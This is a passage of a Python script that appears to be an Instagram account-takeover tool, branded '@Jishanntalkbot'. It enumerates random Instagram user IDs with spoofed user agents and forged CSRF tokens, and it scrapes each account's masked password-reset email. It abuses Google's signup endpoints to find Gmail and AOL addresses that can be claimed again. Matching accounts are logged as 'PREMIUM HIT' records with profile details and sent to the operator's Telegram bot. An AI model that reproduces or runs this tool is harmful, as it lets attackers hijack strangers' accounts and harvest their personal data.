    if rest_web_check_email(aol_address):
        good_insta += 1
        caol(aol_address, token, chat_id, user)
    else:
        bad_insta += 1


def gtokens():
    max_retries = 2
    endpoint = "/signin/v2/usernamerecovery?flowName=GlifWebSignIn&flowEntry=ServiceLogin&hl=en-GB"
    for attempt in range(max_retries + 1):
        try:
            ingilizalfabesiamk = 'abcdefghijklmnopqrstuvwxyz'
            n1 = ''.join(choice(ingilizalfabesiamk) for _ in range(randrange(6, 9)))
            n2 = ''.join(choice(ingilizalfabesiamk) for _ in range(randrange(3, 9)))
            host = ''.join(choice(ingilizalfabesiamk) for _ in range(randrange(15, 30)))
            headers = {
                'accept': '*/*',
                'accept-language': 'en-GB,en;q=0.9',
                'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
                'google-accounts-xsrf': '1',
                'user-agent': random.choice(USER_AGENTS)
            }
            res1 = requests.get(f"{CONFIG['google_url']}{endpoint}", headers=headers)
            if res1.status_code != 200:
                continue
            tok = re.search(r'data-initial-setup-data="%.@.null,null,null,null,null,null,null,null,null,&quot;(.*?)&quot;,null,null,null,&quot;(.*?)&', res1.text)
            if not tok:
                continue
            tl = tok.group(2)
            cookies = {'__Host-GAPS': host}
            headers.update({
                'authority': 'accounts.google.com',
                'origin': CONFIG["google_url"],
                'referer': f"{CONFIG['google_url']}/signup/v2/createaccount?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&theme=mn",
                'user-agent': random.choice(USER_AGENTS)
            })
            data = {
                'f.req': f'["{tl}","{n1}","{n2}","{n1}","{n2}",0,0,null,null,"web-glif-signup",0,null,1,[],1]',
                'deviceinfo': '[null,null,null,null,null,"NL",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,2,null,0,1,"",null,null,2,2]'
            }
            response = requests.post(
                f"{CONFIG['google_url']}/_/signup/validatepersonaldetails",
                cookies=cookies, headers=headers, data=data
            )
            tl_new = response.text.split('",null,"')[1].split('"')[0] if '",null,"' in response.text else None
            if tl_new:
                tl = tl_new
            host = response.cookies.get_dict().get('__Host-GAPS', host)
            with open(CONFIG["token_file"], 'w') as f:
                f.write(f"{tl}//{host}\n")
            return True
        except Exception:
            continue
    try:
        headers = {
            'accept': '*/*',
            'accept-language': 'en',
            'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
            'origin': 'https://accounts.google.com',
            'referer': 'https://accounts.google.com/',
            'user-agent': random.choice(USER_AGENTS),
            'x-goog-ext-278367001-jspb': '["GlifWebSignIn"]',
            'x-same-domain': '1'
        }
        params = {
            'rpcids': 'NHJMOd',
            'source-path': '/lifecycle/steps/signup/username',
            'hl': 'en'
        }
        email = ''.join(choice('abcdefghijklmnopqrstuvwxyz1234567890.') for _ in range(randrange(16, 26)))
        data = f'f.req=%5B%5B%5B%22NHJMOd%22%2C%22%5B%5C%22{email}%5C%22%2C0%2C0%2C1%2C%5Bnull%2Cnull%2Cnull%2Cnull%2C1%2C17359%5D%2C0%2C40%5D%22%2Cnull%2C%22generic%22%5D%5D%5D'
        response = requests.post(
            'https://accounts.google.com/lifecycle/_/AccountLifecyclePlatformSignupUi/data/batchexecute',
            params=params, headers=headers, data=data
        )
        tl_match = re.search(r'"TL:([^"]+)"', response.text)
        if tl_match:
            tl = tl_match.group(1)
            host = ''.join(choice('abcdefghijklmnopqrstuvwxyz') for _ in range(randrange(15, 30)))
            with open(CONFIG["token_file"], 'w') as f:
                f.write(f"{tl}//{host}\n")
            return True
    except Exception:
        pass
    return False

def save_hit(username, domain, user, token, chat_id):
    global hits, total, good_insta, follower_0_50, follower_50_250, follower_250_plus, latest_hit_dict
    reset_text = rest_v1(username)

    if reset_text != "-" and '@' in reset_text:
        reset_domain = reset_text.split('@')[1].lower()
        if reset_domain != domain.lower():
            return

        masked_prefix = reset_text.split('@')[0].lower()
        un_lower = username.lower()

        if '*' in masked_prefix:
            parts = masked_prefix.split('*')
            start_str = parts[0]
            end_str = parts[-1]

            match_start = un_lower.startswith(start_str) if start_str else True
            match_end = un_lower.endswith(end_str) if end_str else True
            if match_start and match_end:
                pass

    with hit_lock:
        user.setdefault('follower_count', 0)
        user.setdefault('following_count', 0)
        user.setdefault('media_count', 0)
        user.setdefault('is_private', False)

        new_api_data = get_instagram_profile(username)
        if new_api_data and 'data' in new_api_data and 'user' in new_api_data['data']:
            new_user = new_api_data['data']['user']
            if new_user:
                user['follower_count'] = new_user.get('edge_followed_by', {}).get('count', 0)
                user['following_count'] = new_user.get('edge_follow', {}).get('count', 0)
                user['media_count'] = new_user.get('edge_owner_to_timeline_media', {}).get('count', 0)
                user['is_private'] = new_user.get('is_private', False)

                bio_val = new_user.get('biography')
                if not bio_val and new_user.get('biography_with_entities'):
                    bio_val = new_user['biography_with_entities'].get('raw_text')
                if bio_val is not None:
                    user['biography'] = bio_val
                timeline_data = new_user.get('edge_owner_to_timeline_media')
                if timeline_data:
                    user['edge_owner_to_timeline_media'] = timeline_data

                user['highlight_reel_count'] = new_user.get('highlight_reel_count', 0)

                if new_user.get('category_name'):
                    user['category_name'] = new_user['category_name']
                if new_user.get('business_email'):
                    user['business_email'] = new_user['business_email']
                if new_user.get('business_phone_number'):
                    user['business_phone_number'] = new_user['business_phone_number']
                if new_user.get('external_url'):
                    user['external_url'] = new_user['external_url']
                user['fbid'] = new_user.get('fbid')
                user['has_onboarded_to_text_post_app'] = new_user.get('has_onboarded_to_text_post_app')
                user['is_verified'] = new_user.get('is_verified')
                user['full_name'] = new_user.get('full_name')

        followers = user.get('follower_count', 1)

        user_id = user.get('pk', 'None')
        posts = user.get('media_count', 0)

        hits += 1
        total += 1

        if followers < 50:
            follower_0_50 += 1
        elif followers < 250:
            follower_50_250 += 1
        else:
            follower_250_plus += 1

        current_hit_number = total

        category = user.get('category_name')
        category_str = category if category else "None"

        if reset_text != "-" and '@' in reset_text:
            masked_email_display = mask_email(reset_text)
        else:

            biz_email = user.get('business_email', '')
            if biz_email:
                masked_email_display = mask_email(biz_email)
            else:
                masked_email_display = "Check from instagram"

      
        biz_phone = user.get('business_phone_number', '')
        phone_display = mask_phone(biz_phone)

        highlight_count = user.get('highlight_reel_count')
        if highlight_count is None: highlight_count = 0

        external_url = user.get('external_url', '')
        external_url_str = external_url if external_url else "Fxcked"

        fbid_str = user.get('fbid') or "no"
        threads_str = "yes" if user.get('has_onboarded_to_text_post_app') else "Fxcked"
        verified_str = "yes" if user.get('is_verified') else "no"
        full_name_str = user.get('full_name') or "None"

        bio_str = user.get('biography')
        if not bio_str: bio_str = "Yok"

        post_dates = "...."
        timeline = user.get('edge_owner_to_timeline_media', {}).get('edges', [])
        if timeline:
            try:
                last_ts = timeline[0]['node']['taken_at_timestamp']
                first_ts = timeline[-1]['node']['taken_at_timestamp']
                post_dates = f"First: {datetime.fromtimestamp(first_ts).strftime('%d.%m.%Y')} | Last: {datetime.fromtimestamp(last_ts).strftime('%d.%m.%Y')}"
            except:
                pass

        if not about_tokens.get("fb_dtsg"):
            about_refresh_tokens(ABOUT_COOKIE_STR, username)
        about = get_about_account(user_id, username)
        join_date = about.get("join_date") or str(gdate(user_id))
        country_name = about.get("country") or "-"
        country_flag = get_country_flag(country_name)
        country_display = f"{country_name} {country_flag}".strip() if country_flag else country_name

        if JISHAN_INFO.get("jishan_country", False):
            if not country_flag or country_name in ["-", "Paylaşılmadı", "None", ""]:
                return
        former = ", ".join(about.get("former_usernames", [])) or "-"

        if JISHAN_INFO.get("jishan_about_info", True):
            about_lines = (
                f"✧ ᴅᴀᴛᴇ ᴊᴏɪɴᴇᴅ ➤ {join_date}\n"
                f"✧ ᴄᴏᴜɴᴛʀʏ ➤ {country_display}\n"
                f"✧ ғᴏʀᴍᴇʀ ɴᴀᴍᴇs ➤ {former}\n"
            )
        else:
            about_lines = ""


        latest_hit_dict = {
            "user": f"@{username}",
            "domain": domain,
            "followers": str(followers),
            "country": country_display,
            "year": join_date
        }

        output=f"""
╭━━━━━━━✦ 𝐏𝐑𝐄𝐌𝐈𝐔𝐌 • 𝐇𝐈𝐓 ✦━━━━━━╮            
┣━━━━━━━━━━━━━━━━━━━━━━━━━━━━

  ⟡ 𝑵𝒂𝒎𝒆         ➜ {user.get('full_name', 'Not Specified')}
  ⟡ 𝑼𝒔𝒆𝒓𝒏𝒂𝒎𝒆   ➜ @{username}
  ⟡ 𝑬𝒎𝒂𝒊𝒍         ➜ {masked_email_display}
  
┣━━━━━━━━━━━━━━━━━━━━━━━━━━━━

  ⟡ 𝑭𝒐𝒍𝒍𝒐𝒘𝒆𝒓𝒔    ➜ {followers}
  ⟡ 𝑭𝒐𝒍𝒍𝒐𝒘𝒊𝒏𝒈    ➜ {user.get('following_count', 0)}
  ⟡ 𝑷𝒐𝒔𝒕𝒔           ➜ {posts}
  ⟡ 𝒀𝒆𝒂𝒓            ➜ {join_date}
┣━━━━━━━━━━━━━━━━━━━━━━━━━━━━

  ⟡ 𝑼𝑹𝑳
https://www.instagram.com/{username}

┣━━━━━━━━━━━━━━━━━━━━━━━━━━━━
╰━━━━━✦ 𝐁𝐘 • @Jishanntalkbot ✦━━━━━╯

"""
    with open(CONFIG["output_file"], 'a', encoding='utf-8') as f:
        f.write(output + "\n\n")
    try:
        requests.post(
            f"https://api.telegram.org/bot{token}/sendMessage",
            json={"chat_id": chat_id, "text": output},
            timeout=15
        )
    except:
        pass

def cgmail(email, token, chat_id, user, session):
    global bad_email
    try:
        if '@' in email:
            username_part = email.split('@')[0]
        else:
            username_part = email
        with open(CONFIG["token_file"], 'r') as f:
            line = f.read().splitlines()[0]
            tl, line_host = line.split('//')
        cookies = {'__Host-GAPS': line_host}
        headers = {
            'authority': 'accounts.google.com',
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.9',
            'content-type': CONFIG["form_type"],
            'google-accounts-xsrf': '1',
            'origin': CONFIG["google_url"],
            'referer': f"https://accounts.google.com/signup/v2/createusername?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&TL={tl}",
            'user-agent': random.choice(USER_AGENTS)
        }
        params = {'TL': tl}
        data = (
            f"continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&ddm=0&flowEntry=SignUp&service=mail&theme=mn"
            f"&f.req=%5B%22TL%3A{tl}%22%2C%22{username_part}%22%2C0%2C0%2C1%2Cnull%2C0%2C5167%5D"
            "&azt=AFoagUUtRlvV928oS9O7F6eeI4dCO2r1ig%3A1712322460888&cookiesDisabled=false"
            "&deviceinfo=%5Bnull%2Cnull%2Cnull%2Cnull%2Cnull%2C%22NL%22%2Cnull%2Cnull%2Cnull%2C%22GlifWebSignIn%22"
            "%2Cnull%2C%5B%5D%2Cnull%2Cnull%2Cnull%2Cnull%2C2%2Cnull%2C0%2C1%2C%22%22%2Cnull%2Cnull%2C2%2C2%5D"
            "&gmscoreversion=undefined&flowName=GlifWebSignIn&"
        )
        resp = session.post(
            f"{CONFIG['google_url']}/_/signup/usernameavailability",
            params=params, cookies=cookies, headers=headers, data=data
        )
        if '"gf.uar",1' in resp.text:
            save_hit(username_part, "gmail.com", user, token, chat_id)
        else:
            bad_email += 1
    except:
        bad_email += 1

def gdate(user_id):
    try:
        user_id = int(user_id)
        for lower, upper, year in CONFIG["id_ranges"]:
            if lower <= user_id <= upper:
                return year
        return 2023
    except Exception:
        return 2023

def get_date_range():

    min_id = 17750001
    max_id = 78313496938
    return min_id, max_id

def sinsta(min_id, max_id, token, chat_id):
    session = requests.Session()

    while True:
        try:

            user_id = random.randrange(min_id, max_id)
            rnd = str(random.randint(2500000000, 21254029834))
            user_agent = "Instagram 311.0.0.32.118 Android (" + ["23/6.0", "24/7.0", "25/7.1.1", "26/8.0", "27/8.1", "28/9.0"][random.randint(0, 5)] + "; " + str(random.randint(100, 1300)) + "dpi; " + str(random.randint(200, 2000)) + "x" + str(random.randint(200, 2000)) + "; " + ["SAMSUNG", "HUAWEI", "LGE/lge", "HTC", "ASUS", "ZTE", "ONEPLUS", "XIAOMI", "OPPO", "VIVO", "SONY", "REALME"][random.randint(0, 11)] + "; SM-T" + rnd + "; SM-T" + rnd + "; qcom; en_US; 545986" + str(random.randint(111, 999)) + ")"

            csrf_token = ''.join(random.choices(string.ascii_letters + string.digits, k=32))

            headers = {
                'accept': '*/*',
                'accept-language': 'en-US,en;q=0.9',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': 'https://www.instagram.com',
                'user-agent': user_agent,
                'x-csrftoken': csrf_token,
            }

            data = {
                'variables': json.dumps({
                    "id": str(user_id),
                    "location_id": "",
                    "shared_entity_id": "",
                    "shid": "",
                    "skip_location": True,
                    "skip_sharer": True,
                    "skip_user": False
                }),
                'doc_id': '23907016675582737',
            }

            resp = session.post('https://www.instagram.com/graphql/query', headers=headers, data=data, cookies={'csrftoken': csrf_token})

            if resp.status_code == 200:
                result = resp.json()
                if 'data' in result and result['data'] and 'fetch__XDTUserDict' in result['data']:
                    user_info = result['data']['fetch__XDTUserDict']

                    if user_info and user_info.get('username'):
                        username = user_info['username']
                        pk = user_info.get('pk', user_id)
                        user = {'pk': pk, 'username': username}


                        cinstagram(username, token, chat_id, user, session)
        except Exception:
            continue

import os
import sys
import shutil
# COLORS
PINK1 = "\033[38;5;213m"
PINK2 = "\033[38;5;218m"
PINK3 = "\033[38;5;225m"
WHITE = "\033[1;37m"
RED = "\033[1;31m"
RESET = "\033[0m"



def main():
    global TOKEN, CHAT_ID

    os.system("cls" if os.name == "nt" else "clear")

    

    print(f"""{PINK1}
╔═══════════════════🌸 𝐒𝐄𝐒𝐒𝐈𝐎𝐍 𝐒𝐄𝐓𝐔𝐏 🌸═══════════════════╗
{RESET}""")

    TOKEN = input(
        f"""{PINK2}
│ 🤖 𝐁𝐎𝐓 𝐓𝐎𝐊𝐄𝐍 
│
└─➤ {WHITE}"""
    ).strip()

    print(f"{PINK1}╠══════════════════════════════════════════════════════════════╣{RESET}")

    CHAT_ID = input(
        f"""{PINK2}
│ 💬 𝐂𝐇𝐀𝐓 𝐈𝐃 
│
└─➤ {WHITE}"""
    ).strip()

    print(f"{PINK1}╚══════════════════════════════════════════════════════════════╝{RESET}\n")

    if not TOKEN or not CHAT_ID:
        print(f"""{RED}
╭──────────────────────────────────────────────╮
│              ❌ 𝐈𝐍𝐕𝐀𝐋𝐈𝐃 𝐂𝐎𝐍𝐅𝐈𝐆              │
├──────────────────────────────────────────────┤
│                                              │
│   Please enter a valid Bot Token & Chat ID.  │
│                                              │
╰──────────────────────────────────────────────╯
{RESET}""")
        sys.exit(1)

    print(f"""{PINK3}
╭──────────────────────────────────────────────╮
│            ✦ 𝐒𝐄𝐒𝐒𝐈𝐎𝐍 𝐈𝐍𝐈𝐓𝐈𝐀𝐋𝐈𝐙𝐄𝐃 ✦           │
╰──────────────────────────────────────────────╯
{RESET}
""")

    min_followers = 5

    global ABOUT_SESSION_ID, ABOUT_CSRF_TOKEN, ABOUT_DS_USER_ID, ABOUT_COOKIE_STR
    _next_about_session()
    about_refresh_tokens(ABOUT_COOKIE_STR)
    Thread(target=about_token_refresher, daemon=True).start()


    min_id, max_id = 17750001, 78313496938
    gtokens()
    Thread(target=ustats, daemon=True).start()

    MAX_WORKERS = 100
    with ThreadPoolExecutor(max_workers=MAX_WORKERS) as executor:
        futures = [
            executor.submit(sinsta, min_id, max_id, TOKEN, CHAT_ID)
            for _ in range(MAX_WORKERS)
        ]

        try:
            for future in as_completed(futures):
                try:
                    future.result()
                except:
                    pass
        except KeyboardInterrupt:
            executor.shutdown(wait=False, cancel_futures=True)
            sys.exit(0)

if __name__ == "__main__":
    main()